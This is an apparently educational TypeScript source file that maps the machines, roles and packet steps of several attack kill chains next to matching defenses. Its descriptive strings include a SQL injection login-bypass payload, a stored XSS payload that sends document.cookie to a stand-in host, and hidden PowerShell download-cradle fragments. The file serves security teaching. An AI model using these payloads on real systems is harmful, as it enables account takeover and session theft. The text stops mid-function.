import { getStepTelemetry, type PacketStep } from "./killchains";
import type { PhaseMeta } from "./phases";

/**
 * Living architecture topology (Phase C).
 *
 * For every kill chain: the real machines involved — user device, network
 * middleboxes, enterprise servers, attacker infrastructure — grouped in zones,
 * with Lucide icon kinds, roles, and per-component "how a normal app uses this"
 * vs "how this attack abuses it" notes. Plus per-phase packet micro-scripts:
 * the attack version (where the phase hijacks the request lifecycle) and the
 * normal version (the same lifecycle working benignly), used by
 * ArchitectureCanvas (traveling packet chip) and PacketJourney (synced list).
 */

export type Zone = "attacker" | "network" | "server";

export type ComponentKind =
  | "laptop"
  | "phone"
  | "browser"
  | "mail"
  | "dns"
  | "shield"
  | "server"
  | "database"
  | "idp"
  | "cloud"
  | "globe"
  | "skull"
  | "wifi"
  | "usb"
  | "router"
  | "game"
  | "file"
  | "terminal";

export interface ComponentDef {
  id: string;
  label: string;
  sublabel: string;
  kind: ComponentKind;
  zone: Zone;
  x: number;
  y: number;
  /** What this machine does in a normally-working app/system. */
  role: string;
  /** How the current attack abuses this machine. */
  attackUse: string;
  defenseId?: string;
}

export interface WireDef {
  from: string;
  to: string;
}

export interface TopoDef {
  components: ComponentDef[];
  wires: WireDef[];
  roles: {
    client: string;
    dns?: string;
    server?: string;
    data?: string;
    attacker?: string;
    gateway?: string;
    identity?: string;
    proxy?: string;
    phone?: string;
  };
}

export interface MicroPacket {
  label: string;
  proto: string;
  fromId: string;
  toId: string;
  detail: string;
  /** Packet direction: request goes out, response comes back. */
  dir?: "req" | "res";
}

export interface Point {
  x: number;
  y: number;
}

function quadPoint(p0: Point, c: Point, p1: Point, t: number): Point {
  const mt = 1 - t;
  return {
    x: mt * mt * p0.x + 2 * mt * t * c.x + t * t * p1.x,
    y: mt * mt * p0.y + 2 * mt * t * c.y + t * t * p1.y,
  };
}

/**
 * Obstacle-aware quadratic wire routing. Starts with a small perpendicular
 * lane offset and bends further until the curve clears every unrelated
 * component (so packets never travel visually through another machine).
 */
export function routeWire(
  from: ComponentDef,
  to: ComponentDef,
  obstacles: ComponentDef[],
  laneIndex = 0
): { d: string; mid: Point } {
  const p0 = { x: from.x, y: from.y };
  const p1 = { x: to.x, y: to.y };
  const mx = (p0.x + p1.x) / 2;
  const my = (p0.y + p1.y) / 2;
  const dx = p1.x - p0.x;
  const dy = p1.y - p0.y;
  const len = Math.hypot(dx, dy) || 1;
  const nx = -dy / len;
  const ny = dx / len;
  const others = obstacles.filter((o) => o.id !== from.id && o.id !== to.id);
  const sign = laneIndex % 2 === 0 ? 1 : -1;
  let offset = sign * (16 + (laneIndex % 3) * 10);

  const clears = (c: Point) =>
    others.every((o) => {
      for (let t = 0.15; t <= 0.85; t += 0.07) {
        const q = quadPoint(p0, c, p1, t);
        if (Math.hypot(q.x - o.x, q.y - o.y) < 46) return false;
      }
      return true;
    });

  let c = { x: mx + nx * offset, y: my + ny * offset };
  for (let attempt = 0; attempt < 10 && !clears(c); attempt++) {
    offset += sign * 22;
    c = { x: mx + nx * offset, y: my + ny * offset };
  }
  // Choose the label point along the curve furthest from every machine so the
  // wire label never sits on top of a node.
  let mid = quadPoint(p0, c, p1, 0.5);
  let best = -1;
  for (let t = 0.2; t <= 0.8; t += 0.05) {
    const q = quadPoint(p0, c, p1, t);
    const clearance = others.reduce(
      (min, o) => Math.min(min, Math.hypot(q.x - o.x, q.y - o.y)),
      Number.POSITIVE_INFINITY
    );
    if (clearance > best) {
      best = clearance;
      mid = q;
    }
  }
  return {
    d: `M ${p0.x} ${p0.y} Q ${c.x} ${c.y} ${p1.x} ${p1.y}`,
    mid,
  };
}

/**
 * Benign, complete request lifecycle for this app on the SAME topology:
 * how it normally works, before the attack corrupts it. Template chosen by
 * topology shape (mail / wireless / endpoint) then chain category.
 */
export function normalWalkthroughFor(topo: TopoDef, category: string): MicroPacket[] {
  const client = R(topo, "client");
  const dns = topo.roles.dns ?? topo.roles.proxy ?? topo.roles.identity ?? topo.roles.server ?? client;
  const server = R(topo, "server");
  const data = R(topo, "data") ?? server;
  const gateway = R(topo, "gateway") ?? server;
  const edge = R(topo, "proxy") ?? server;
  const kinds = new Set(topo.components.map((c) => c.kind));

  const isMail = kinds.has("mail");
  const isWireless = kinds.has("wifi") || kinds.has("router");
  const isEndpoint = kinds.has("file") || kinds.has("usb");

  if (isMail) {
    return [
      mp(topo, "Compose", "SMTP submit", client, gateway, "User writes mail in Outlook; client submits it to the gateway"),
      mp(topo, "SPF check", "DNS TXT", gateway, dns, "Is this sending server allowed to send for the domain?"),
      mp(topo, "DKIM verify", "DNS TXT", gateway, dns, "Signature checked against the published public key"),
      mp(topo, "DMARC alignment", "policy p=reject", gateway, gateway, "SPF or DKIM aligns with From → accept"),
      mp(topo, "Deliver", "SMTP", gateway, server, "Mailbox store receives the message"),
      mp(topo, "Read", "IMAP / OWA", server, client, "Client syncs the inbox and renders the message", "res"),
    ];
  }

  if (isWireless) {
    return [
      mp(topo, "ARP request", "ARP broadcast", client, gateway, "Who has the gateway's IP address?"),
      mp(topo, "ARP reply", "ARP", gateway, client, "Gateway answers with its real MAC (validated by DAI)", "res"),
      mp(topo, "Connect", "TLS 1.3", client, server, "Browser opens an encrypted connection to the site"),
      mp(topo, "Response", "HTTPS 200", server, client, "Page content returns encrypted end-to-end", "res"),
    ];
  }

  if (isEndpoint) {
    return [
      mp(topo, "Open document", "Office → policy", client, gateway, "Word asks the macro / AV policy before running anything"),
      mp(topo, "Policy verdict", "EDR allow", gateway, client, "No macros from the internet → document renders as text", "res"),
      mp(topo, "Read file", "SMB / local", client, server, "Content read from local disk or shares"),
      mp(topo, "User views it", "UI", client, client, "Nothing executes; user reads the document"),
    ];
  }

  if (category === "social") {
    return [
      mp(topo, "Message arrives", "Chat DM", server, client, "From a known contact through the platform", "res"),
      mp(topo, "Reply", "Chat", client, server, "Conversation stays in-app"),
      mp(topo, "Platform checks", "Trust & safety", server, client, "Verified account, normal activity", "res"),
    ];
  }

  // Web / identity lifecycle (also used for cloud/OAuth chains).
  return [
    mp(topo, "Type the URL", "DNS query", client, dns, "Browser asks where the site is"),
    mp(topo, "DNS answer", "DNS 53/UDP", dns, client, "Resolver returns the IP (cached per TTL)", "res"),
    mp(topo, "TCP handshake", "TCP 443", client, edge, "SYN → SYN-ACK → ACK opens the connection"),
    mp(topo, "TLS + certificate", "TLS 1.3", client, edge, "ClientHello (SNI) → ServerHello + cert; browser validates the real domain"),
    mp(topo, "HTTP request", "HTTPS GET", client, edge, "GET /dashboard with cookies and headers"),
    mp(topo, "Forward to app", "load balancer", edge, server, "Edge picks a healthy app instance"),
    mp(topo, "App queries DB", "SQL prepared", server, data, "SELECT … WHERE email = ? (bound parameter)"),
    mp(topo, "DB returns rows", "SQL result", data, server, "Only the matching user row (index scan)", "res"),
    mp(topo, "200 OK + Set-Cookie", "HTTPS", server, client, "Session cookie: HttpOnly; Secure; SameSite", "res"),
    mp(topo, "Render", "browser", client, client, "Page painted; next request reuses the kept-alive connection"),
  ];
}

function comp(
  id: string,
  label: string,
  sublabel: string,
  kind: ComponentKind,
  zone: Zone,
  x: number,
  y: number,
  role: string,
  attackUse: string,
  defenseId?: string
): ComponentDef {
  return { id, label, sublabel, kind, zone, x, y, role, attackUse, defenseId };
}

const w = (from: string, to: string): WireDef => ({ from, to });

// ---------------------------------------------------------------------------
// Per-chain topologies. Zones (1000x330 stage):
//   attacker x 30-280 | network x 330-540 | user+servers x 590-970
//   rows y=85 (top) / y=205 (bottom)
// ---------------------------------------------------------------------------

const TOPOS: Record<string, TopoDef> = {
  "kc-smtp-phish": {
    components: [
      comp("att-relay", "Attacker Relay", "mail-relay-192.ru", "skull", "attacker", 95, 100, "Attacker SMTP relay on a compromised/VPS host. No legitimate role.", "Forges the From header (lookalike micr0soft domain) and injects mail with no SPF/DKIM alignment.", undefined),
      comp("att-op", "Attacker PC", "domain + lure kit", "terminal", "attacker", 215, 215, "Attacker's workstation: registers lookalike domains, crafts lures (GoPhish-style).", "Runs the recon + resource-development phases before delivery.", undefined),
      comp("dns", "DNS Resolver", "queries TXT/MX", "dns", "network", 380, 100, "Answers name lookups: MX records, and SPF/DKIM/DMARC TXT records mail servers use to verify senders.", "The gateway's DMARC check lands here — the attack only works if policy is p=none.", undefined),
      comp("gateway", "Mail Gateway", "SPF/DKIM/DMARC check", "shield", "server", 640, 100, "Enterprise mail gateway: verifies SPF/DKIM/DMARC alignment, rewrites URLs, quarantines failures.", "With DMARC p=reject this machine drops the forged mail. At p=none it logs and delivers it.", "def-dmarc"),
      comp("mailserver", "Mail Server", "Exchange / M365", "mail", "server", 790, 205, "Stores employee mailboxes and delivers mail to clients (IMAP/OWA/Graph).", "Delivers the spoofed lure into the victim inbox; later hosts hidden inbox rules.", undefined),
      comp("userpc", "User PC", "Outlook + browser", "laptop", "server", 925, 100, "Employee workstation: Outlook shows mail; browser follows links.", "Clicking 'Verify MFA' opens the cloned portal and submits credentials.", undefined),
    ],
    wires: [w("att-relay", "gateway"), w("gateway", "dns"), w("gateway", "mailserver"), w("mailserver", "userpc"), w("userpc", "att-relay"), w("att-op", "att-relay")],
    roles: { client: "userpc", dns: "dns", server: "mailserver", gateway: "gateway", attacker: "att-relay" },
  },

  "kc-aitm-proxy": {
    components: [
      comp("att-vps", "Attacker VPS", "edge-auth.net", "skull", "attacker", 95, 100, "Attacker's cheap hosting server running a reverse-proxy phishlet (Evilginx-style).", "Proxies the real IdP byte-for-byte, rewrites hosts/headers, captures the session cookie.", undefined),
      comp("att-store", "Cookie Store", "stolen sessions DB", "database", "attacker", 215, 215, "Attacker's database of harvested session cookies/tokens.", "Stores the captured ESTSAUTHPERSISTENT cookie for replay.", undefined),
      comp("dns", "DNS Resolver", "resolves lookalike", "dns", "network", 380, 100, "Turns hostnames into IPs — including the lookalike login-…edge-auth.net name.", "A valid cert + convincing subdomain make the proxy domain look legitimate.", undefined),
      comp("idp", "Real IdP", "company-sso.com", "idp", "server", 660, 85, "The real identity provider (Microsoft/Okta): checks password + MFA, issues session cookie.", "Unknowingly authenticates the victim through the proxy and issues the cookie the proxy copies.", "def-fido2"),
      comp("appserver", "App Server", "Outlook / SSO apps", "server", "server", 810, 205, "Enterprise apps behind SSO (mail, portals) that trust the IdP session.", "Accepts the replayed cookie as a fully authenticated session — no MFA re-prompt.", undefined),
      comp("userpc", "User Browser", "Chrome / Edge", "browser", "server", 925, 100, "Employee browser: loads pages, stores cookies, completes MFA.", "Everything typed (password + TOTP/push) is relayed live by the proxy. FIDO2 passkeys would refuse this origin.", undefined),
    ],
    wires: [w("userpc", "dns"), w("userpc", "att-vps"), w("att-vps", "idp"), w("att-vps", "att-store"), w("idp", "appserver"), w("att-store", "appserver")],
    roles: { client: "userpc", dns: "dns", server: "appserver", data: "att-store", attacker: "att-vps", identity: "idp", proxy: "att-vps" },
  },

  "kc-oauth-consent": {
    components: [
      comp("att-app", "Rogue OAuth App", "TenantGuard (unverified)", "skull", "attacker", 95, 100, "Attacker's app registered in their own tenant, requesting delegated Graph scopes.", "Its redirect_uri receives the auth code; it exchanges it for a persistent refresh token.", undefined),
      comp("att-cb", "Attacker Callback", "collector…/cb", "server", "attacker", 215, 215, "Attacker's HTTPS endpoint that receives the OAuth authorization code.", "Trades code → access+refresh tokens, then calls Graph API nightly.", undefined),
      comp("dns", "DNS Resolver", "login.microsoft…", "dns", "network", 380, 205, "Resolves the GENUINE Microsoft authorization endpoint — identical to a real sign-in.", "The genuine domain is why URL filters wave this link through.", undefined),
      comp("idp", "Real IdP + Consent", "login.microsoftonline.com", "idp", "server", 660, 85, "Microsoft identity platform: authenticates the user and shows the app-consent screen with requested scopes.", "Issues the token grant to the rogue app if user self-consent is allowed. Admin-consent policy blocks high-risk scopes here.", "def-oauth"),
      comp("graph", "Graph API", "Mail • OneDrive • Files", "cloud", "server", 810, 205, "Microsoft Graph API: mail/files endpoints the rogue app was granted delegated access to.", "Silent bulk reads via stolen refresh token — survives password resets.", undefined),
      comp("userpc", "User Browser", "signs in for real", "browser", "server", 925, 100, "Employee browser: real Microsoft sign-in + MFA, then the consent prompt.", "Clicking Accept grants Mail.ReadWrite + offline_access with no password ever typed.", undefined),
    ],
    wires: [w("userpc", "idp"), w("userpc", "dns"), w("idp", "att-cb"), w("att-cb", "idp"), w("att-cb", "graph"), w("att-app", "att-cb")],
    roles: { client: "userpc", dns: "dns", server: "graph", attacker: "att-app", identity: "idp", proxy: "att-cb" },
  },

  "kc-macro-ransomware": {
    components: [
      comp("att-c2", "Attacker C2", "91.214.124.19:443", "skull", "attacker", 95, 100, "Attacker's command-and-control server hosting stage-2 payloads and ransomware keys.", "Receives beacons, serves the encryptor, collects keys.", undefined),
      comp("att-op", "Attacker PC", "macro builder", "terminal", "attacker", 215, 215, "Builds the .docm with hidden VBA (AutoOpen → powershell -enc).", "Times delivery to the real payroll/bonus schedule.", undefined),
      comp("edr", "EDR + Macro Policy", "blocks Office children", "shield", "server", 640, 100, "Endpoint protection + Intune/GPO: blocks internet-origin macros and Office→PowerShell child processes.", "Quarantines winword→cmd→powershell trees. Audit-only mode here is the hole.", "def-edr"),
      comp("filesrv", "File Server", "Finance / HR shares", "file", "server", 810, 205, "Shared drives holding finance/HR documents and backup configs.", "Encryption walks these shares host-by-host in minutes.", undefined),
      comp("userpc", "User PC", "Word + PowerShell", "laptop", "server", 925, 100, "Employee workstation with Office and an interactive PowerShell.", "Clicking 'Enable Content' runs VBA → hidden PowerShell download cradle.", undefined),
    ],
    wires: [w("att-op", "userpc"), w("userpc", "edr"), w("userpc", "att-c2"), w("userpc", "filesrv"), w("edr", "att-c2")],
    roles: { client: "userpc", server: "filesrv", attacker: "att-c2", gateway: "edr" },
  },

  "kc-mfa-fatigue": {
    components: [
      comp("att-op", "Attacker", "leaked password", "skull", "attacker", 95, 130, "Attacker with a breached/reused password for the victim.", "Replays valid passwords to spam MFA pushes + runs the fake-IT pretext.", undefined),
      comp("idp", "IdP / MFA Server", "Okta-style pushes", "idp", "network", 400, 85, "Identity provider: verifies password, then sends push/MFA challenges via its cloud service.", "Flooded with valid-password attempts; each spawns a push to the phone.", "def-nummatch"),
      comp("vpn", "VPN / SSO Gateway", "internal apps", "server", "server", 660, 205, "VPN + SSO portals that open once MFA succeeds.", "One blind approval = full session as the victim.", undefined),
      comp("phone", "User Phone", "authenticator app", "phone", "server", 925, 205, "Employee phone with the authenticator app receiving push approvals.", "15 buzzing pushes + a fake-IT DM pressure the user into one tired tap.", undefined),
      comp("userpc", "User PC", "VPN client", "laptop", "server", 925, 85, "Employee workstation trying to sign in (or not).", "The victim never started this login — the attacker did.", undefined),
    ],
    wires: [w("att-op", "idp"), w("idp", "phone"), w("phone", "idp"), w("idp", "vpn"), w("vpn", "userpc")],
    roles: { client: "userpc", server: "vpn", attacker: "att-op", identity: "idp", phone: "phone" },
  },

  "kc-kids-coins": {
    components: [
      comp("bot", "Scam Bot", "FreeGameCoins_Bot", "skull", "attacker", 95, 130, "Brand-new fake 'helper' account created to DM strangers.", "Promises 10,000 free coins, asks for the password, demands secrecy.", "def-privacy"),
      comp("chat", "Game Chat", "public lobby DMs", "globe", "network", 400, 130, "The game's chat service relaying DMs between players.", "No password-request filtering here lets the bot reach kids directly.", undefined),
      comp("platform", "Game Platform", "accounts + items DB", "server", "server", 680, 85, "Game servers holding accounts, passwords (hashed), coins and items.", "Once the password is shared, the bot logs in, changes it, trades items away.", undefined),
      comp("kid", "Player Device", "game account", "phone", "server", 925, 130, "Kid's phone/tablet with the game app and chat.", "Replies to the bot and is pressured to share the account password in chat."),
    ],
    wires: [w("bot", "chat"), w("chat", "kid"), w("kid", "platform"), w("bot", "platform")],
    roles: { client: "kid", server: "platform", attacker: "bot" },
  },

  "kc-basic-giveaway": {
    components: [
      comp("att-acct", "Hijacked Account", "@nitro-drops (boosted)", "skull", "attacker", 95, 100, "A real-looking community account the scammer controls.", "Posts the 'free Nitro' lure where everyone trusts it.", undefined),
      comp("shortener", "bit.ly Shortener", "hides destination", "globe", "network", 400, 100, "URL shorteners compress long links into click-friendly short ones.", "Masks nitro-steal-login.xyz behind an innocent-looking bit.ly URL.", "def-expander"),
      comp("fakeserver", "Fake Login Server", "nitro-steal-login.xyz", "server", "attacker", 215, 215, "Attacker's clone of the Discord login page with a 10-minute countdown.", "Harvests entered passwords and replays the lure to friends.", undefined),
      comp("chatplat", "Chat Platform", "Discord servers/DMs", "cloud", "server", 680, 205, "Legit chat platform where communities and friends live.", "Victim's real account is later used to spread the same lure.", undefined),
      comp("userpc", "Player Browser", "phone / PC", "phone", "server", 925, 130, "Player's phone/PC browser and Discord app.", "Taps the short link and types Discord credentials into the fake page."),
    ],
    wires: [w("att-acct", "shortener"), w("shortener", "fakeserver"), w("fakeserver", "userpc"), w("userpc", "chatplat")],
    roles: { client: "userpc", server: "chatplat", attacker: "fakeserver", proxy: "shortener" },
  },

  "kc-arp-mitm": {
    components: [
      comp("att-laptop", "Attacker Laptop", "same LAN • ip_forward=1", "skull", "attacker", 95, 130, "Attacker's laptop joined to the same open LAN/Wi-Fi segment.", "Poisons ARP caches of victim+gateway so all traffic detours through this NIC.", "def-dai"),
      comp("switch", "LAN Switch", "DAI + DHCP snooping", "router", "network", 400, 85, "Managed switch: forwards frames, and with DAI validates ARP replies against DHCP-snooping bindings.", "Without DAI it happily accepts forged gratuitous ARP replies.", undefined),
      comp("gateway", "LAN Gateway", "192.168.1.1", "globe", "network", 400, 215, "Router to the internet; also the ARP entry every host trusts for 'the way out'.", "Tricked into telling the victim 'the attacker is the gateway'.", undefined),
      comp("intranet", "Internet / Intranet", "legacy HTTP apps", "server", "server", 680, 85, "Web/intranet servers the victim connects to — some still cleartext HTTP.", "Cleartext sessions leak cookies/passwords into the attacker's tcpdump.", undefined),
      comp("userpc", "Victim PC", "192.168.1.42", "laptop", "server", 925, 130, "Victim laptop on the shared LAN (192.168.1.42).", "Believes forged ARP replies: sends gateway traffic via the attacker's NIC."),
    ],
    wires: [w("att-laptop", "userpc"), w("att-laptop", "gateway"), w("userpc", "switch"), w("switch", "gateway"), w("gateway", "intranet"), w("att-laptop", "intranet")],
    roles: { client: "userpc", server: "intranet", attacker: "att-laptop", gateway: "switch" },
  },

  "kc-evil-twin": {
    components: [
      comp("rogueap", "Rogue AP", "Cafe_Free_WiFi (-32dBm)", "wifi", "attacker", 95, 100, "Attacker's stronger fake hotspot cloning the café SSID name.", "Auto-joined devices associate here; rogue DHCP/DNS hijacks every lookup to 10.0.0.1.", "def-eviltwin"),
      comp("realap", "Real Café AP", "Cafe_Free_WiFi (-58dBm)", "wifi", "network", 400, 215, "The venue's legitimate (also open) access point.", "Open SSIDs carry no identity proof — names are broadcast in plaintext.", undefined),
      comp("portal", "Fake Captive Portal", "10.0.0.1/wifi-auth", "server", "attacker", 215, 215, "Attacker's clone login page served over the rogue network.", "Prompts for Microsoft/Google credentials 'to unlock Wi-Fi' and stores them.", undefined),
      comp("idp", "Real IdP", "login.microsoftonline.com", "idp", "server", 680, 85, "Real Microsoft sign-in the captured password is immediately tested against.", "Valid creds trigger MFA pushes and password spraying.", undefined),
      comp("userpc", "Phone / Laptop", "auto-join ON", "phone", "server", 925, 130, "Phone/laptop with Wi-Fi auto-join enabled.", "Silently associates to the stronger rogue SSID and meets the fake portal."),
    ],
    wires: [w("rogueap", "userpc"), w("rogueap", "portal"), w("portal", "idp"), w("realap", "userpc")],
    roles: { client: "userpc", server: "idp", attacker: "rogueap", proxy: "portal" },
  },

  "kc-sqli": {
    components: [
      comp("att", "Attacker", "curl / browser", "skull", "attacker", 95, 130, "Attacker probing the public web app with crafted inputs.", "Quote-probes to fingerprint SQL, then sends admin' OR '1'='1' --.", "def-sqli"),
      comp("lb", "Load Balancer", "TLS termination", "globe", "network", 400, 85, "Distributes HTTPS requests across app instances; terminates TLS.", "Forwards the poisoned POST body untouched to the app.", undefined),
      comp("appserver", "Web App Server", "POST /login handler", "server", "server", 660, 85, "App code that reads the form, builds a SQL query, and checks the result.", "String-concatenates input into SQL: the payload rewrites query logic (commented-out password check).", undefined),
      comp("db", "SQL Database", "users table (12,408 rows)", "database", "server", 810, 215, "Relational DB holding user accounts, hashes and roles.", "Returns the first admin row for the tautology → valid admin session with no password.", undefined),
      comp("userpc", "Browser", "customer / admin UI", "browser", "server", 925, 130, "Legitimate users' browsers hitting the same login form.", "The same form the attacker poisons serves real users — until the DB is dumped."),
    ],
    wires: [w("att", "lb"), w("lb", "appserver"), w("appserver", "db"), w("appserver", "userpc"), w("att", "userpc")],
    roles: { client: "userpc", server: "appserver", data: "db", attacker: "att", proxy: "lb" },
  },

  "kc-stored-xss": {
    components: [
      comp("att", "Attacker Browser", "posts payload comment", "skull", "attacker", 95, 100, "Attacker's browser submitting a crafted support-ticket comment.", "Stores <img onerror=fetch(evil.io?c=+document.cookie)> in the DB.", "def-xss"),
      comp("appserver", "Web App Server", "renders ticket HTML", "server", "network", 400, 100, "App that saves comments and renders them into pages for viewers.", "Renders user HTML raw (no escaping): the payload becomes live script.", undefined),
      comp("db", "Database", "comments table", "database", "server", 660, 215, "Stores comments/tickets verbatim.", "Persists the payload so it fires for every future viewer, including admins.", undefined),
      comp("collector", "Cookie Collector", "evil.io/?c=…", "server", "attacker", 215, 215, "Attacker's HTTPS endpoint receiving beaconed cookies.", "Receives session_id=adm_… then replays the admin session.", undefined),
      comp("userpc", "Admin Browser", "views the ticket", "browser", "server", 925, 130, "Admin browser viewing support tickets (administrator session).", "Opening the ticket executes the stored script, which reads document.cookie."),
    ],
    wires: [w("att", "appserver"), w("appserver", "db"), w("db", "appserver"), w("appserver", "userpc"), w("userpc", "collector")],
    roles: { client: "userpc", server: "appserver", data: "db", attacker: "att", proxy: "collector" },
  },

  "kc-usb-drop": {
    components: [
      comp("usb", "Dropped USB", "BadUSB HID keyboard", "usb", "attacker", 95, 130, "A USB device that enumerates as a keyboard and types pre-programmed keystrokes.", "Win+R → powershell -w hidden IEX … in ~2 seconds. No files, no clicks.", "def-usb"),
      comp("edr", "USB Device Control", "vendor-ID allowlist", "shield", "network", 400, 85, "MDM/EDR policy that only trusts known USB vendor IDs and blocks unknown HID/storage.", "Rejects the spoofed keyboard before keystrokes land; employee hands drive to Security.", undefined),
      comp("c2", "Attacker C2", "91.214.124.19:443", "skull", "attacker", 215, 215, "Attacker's listener receiving reverse shells from inside the LAN.", "Outbound 443 usually passes the firewall — shell beacon begins.", undefined),
      comp("lan", "Corporate LAN", "internal shares/apps", "globe", "server", 680, 205, "Internal network the workstation sits on.", "Shell inside the perimeter enables lateral movement.", undefined),
      comp("userpc", "Workstation", "corp-laptop-04", "laptop", "server", 925, 130, "Employee workstation (corp-laptop-04).", "Plugging in the found drive injects keystrokes; shell beacons to C2."),
    ],
    wires: [w("usb", "userpc"), w("userpc", "edr"), w("userpc", "c2"), w("c2", "lan")],
    roles: { client: "userpc", server: "lan", attacker: "usb", gateway: "edr", proxy: "c2" },
  },
};

export function getTopo(chainId: string): TopoDef {
  return TOPOS[chainId] ?? TOPOS["kc-sqli"];
}

// ---------------------------------------------------------------------------
// Packet micro-scripts
// ---------------------------------------------------------------------------

function R(topo: TopoDef, key: keyof TopoDef["roles"]): string {
  return topo.roles[key] ?? topo.roles.client;
}

function labelOf(topo: TopoDef, id: string): string {
  return topo.components.find((c) => c.id === id)?.label ?? id;
}

function mp(
  topo: TopoDef,
  label: string,
  proto: string,
  fromId: string,
  toId: string,
  detail: string,
  dir: "req" | "res" = "req"
): MicroPacket {
  return {
    label,
    proto,
    fromId,
    toId,
    dir,
    detail: `${labelOf(topo, fromId)} → ${labelOf(topo, toId)}: ${detail}`,
  };
}

/** Attack-side micro-steps for one phase, derived from its packet pattern. */
export function microStepsFor(topo: TopoDef, meta: PhaseMeta, step: PacketStep): MicroPacket[] {
  const tel = getStepTelemetry(step);
  const client = R(topo, "client");
  const dns = R(topo, "dns");
  const server = R(topo, "server");
  const data = R(topo, "data") ?? server;
  const attacker = R(topo, "attacker") ?? client;
  const gateway = R(topo, "gateway") ?? server;
  const identity = R(topo, "identity") ?? server;
  const proxy = R(topo, "proxy") ?? attacker;
  const phone = R(topo, "phone") ?? client;
  const art = step.artifactTitle;

  // Network middlebox for recon/resource phases: real DNS component when the
  // topology has one, otherwise the gateway/proxy that fronts the target.
  const middle = topo.roles.dns ?? topo.roles.gateway ?? topo.roles.proxy ?? server;
  const reconTarget = topo.roles.server ?? topo.roles.gateway ?? client;

  switch (meta.packetPattern) {
    case "dns":
      return [
        mp(topo, "Recon sweep", "DNS/OSINT", attacker, middle, `${art} — attacker maps hosts, names and processes from open sources`),
        mp(topo, "Fingerprint reply", "DNS 53/UDP", middle, attacker, `${tel.src} → ${tel.dst}: banners, records and leaks reveal the exact process to imitate`, "res"),
        mp(topo, "Target selected", "—", attacker, reconTarget, "Victim, timing and wording picked — nothing malicious sent yet"),
      ];
    case "tls":
      return [
        mp(topo, "Provision infra", "HTTPS 443", attacker, middle, `Attacker stands up lookalike host / phishlet / rogue app (${tel.dst})`),
        mp(topo, "Certificate issued", "TLS 1.3", middle, attacker, `Valid DV cert — the padlock will look genuine (${tel.tls})`),
        mp(topo, "Weapon ready", "—", attacker, reconTarget, `${art} staged; delivery begins next phase`),
      ];
    case "smtp":
      return [
        mp(topo, "MAIL FROM (forged)", `SMTP ${tel.port}`, attacker, gateway, step.artifactBody.split("\n").slice(0, 2).join(" ") || art),
        mp(topo, "DMARC check", "DNS TXT", gateway, dns, `SPF ${step.artifactTitle.includes("DMARC") ? "softfail" : ""} DKIM none — policy p=none logs & delivers`),
        mp(topo, "Deliver to inbox", "SMTP/IMAP", gateway, server, "Spoofed mail lands in the victim mailbox"),
        mp(topo, "Victim receives", "—", server, client, art, "res"),
      ];
    case "push":
      return [
        mp(topo, "Login with leaked password", "HTTPS 443", attacker, identity, `Valid creds replayed (${tel.src}) — password check passes`),
        mp(topo, `MFA push #1…#15`, "Push", identity, phone, "Repeated sign-ins flood the authenticator (16s apart)"),
        mp(topo, "Fake-IT pretext", "Slack/SMS DM", attacker, phone, "'Tap Approve to clear your VPN loop' — from an external lookalike account"),
        mp(topo, "Blind approve", "Push approve", phone, identity, "One tired tap = authenticated session granted", "res"),
      ];
    case "oauth":
      return [
        mp(topo, "Authorize URL (genuine MS)", "HTTPS 443", client, identity, "login.microsoftonline.com — real domain, rogue app behind it"),
        mp(topo, "Consent granted", "OAUTH", client, identity, "Mail.ReadWrite + Files.ReadWrite.All + offline_access scopes accepted"),
        mp(topo, "Code → callback", "302 redirect", identity, proxy, "Authorization code delivered to attacker's redirect_uri"),
        mp(topo, "Token exchange", "POST /token", proxy, identity, "Code exchanged for access + refresh tokens"),
        mp(topo, "Graph exfil", "GET /v1.0/me/messages", proxy, server, "Bulk mail/file reads begin — nightly, silent"),
      ];
    case "exec":
      return [
        mp(topo, "Doc delivered", `SMTP/file ${tel.port}`, attacker, client, art),
        mp(topo, "User enables content", "VBA AutoOpen", client, client, "Hidden macro starts: winword → cmd → powershell -enc"),
        mp(topo, "Stage-2 fetch", "HTTPS download", client, attacker, "PowerShell pulls payload into memory (no file on disk)"),
        mp(topo, "Child-process check", "EDR policy", client, gateway, "EDR sees Office spawning PowerShell — blocks only if ASR is enforced"),
      ];
    case "beacon":
      return [
        mp(topo, "Beacon check-in", "HTTPS 443", client, attacker, `Jittered interval, ${tel.bytes} (${tel.tls})`),
        mp(topo, "Tasking received", "HTTPS 443", attacker, client, "Next command: enumerate / encrypt / move laterally", "res"),
        mp(topo, "Dwell continues", "—", client, attacker, step.artifactTitle),
      ];
    case "exfil":
      return [
        mp(topo, "Chunk 1 — messages", `GET ${tel.port}`, attacker, server, "Bulk export begins (Graph / DB dump / file sync)"),
        mp(topo, "Chunk 2 — files", "HTTPS 443", attacker, server, "Mail + Drive/files mirrored to attacker storage"),
        mp(topo, "Refresh-token reuse", "OAUTH", attacker, identity, "New access tokens minted silently — password resets don't stop it"),
      ];
    case "arp":
      return [
        mp(topo, "Forged ARP reply (gateway)", "ARP broadcast", attacker, client, "192.168.1.1 is-at ATTACKER MAC — victim cache poisoned"),
        mp(topo, "Forged ARP reply (victim)", "ARP broadcast", attacker, gateway, "192.168.1.42 is-at ATTACKER MAC — router poisoned back", "res"),
        mp(topo, "Traffic rerouted", "Ethernet frames", client, attacker, "All victim packets detour through the attacker's NIC (ip_forward=1)"),
        mp(topo, "Forward + sniff", "TCP/IP", attacker, server, "ip_forward keeps victim online while tcpdump captures cleartext"),
      ];
    case "redirect":
      return [
        mp(topo, "GET short link", "HTTP 302", client, proxy, "bit.ly/free-nitro-claim-fast — real domain hidden"),
        mp(topo, "302 Found", "HTTP 302", proxy, attacker, "Location: nitro-steal-login.xyz/auth (+ urgency timer)", "res"),
        mp(topo, "Fake page loads", "HTTPS 443", attacker, client, "Cloned login — the padlock/domain are the attacker's"),
      ];
    case "dm":
      return [
        mp(topo, "Lure DM sent", "Chat/SMS", attacker, client, art),
        mp(topo, "Victim replies / acts", "Chat/SMS", client, attacker, "Urgency + secrecy pressure ('don't tell your parents')", "res"),
        mp(topo, "Follow-on spread", "Chat/SMS", attacker, client, "Stolen account messages friends with the same lure"),
      ];
    case "http":
    default: {
      // Web-shaped phases (AiTM gets its proxy-relay variant via roles.proxy != attacker check below).
      const proxyLabel = labelOf(topo, proxy).toLowerCase();
      const proxySub = topo.components.find((c) => c.id === proxy)?.sublabel ?? "";
      const isAitm = proxyLabel.includes("vps") || proxySub.toLowerCase().includes("edge-auth");
      if (isAitm) {
        return [
          mp(topo, "DNS lookup (lookalike)", "DNS 53/UDP", client, dns, "login-company-sso.com.edge-auth.net — valid cert, wrong registrable domain"),
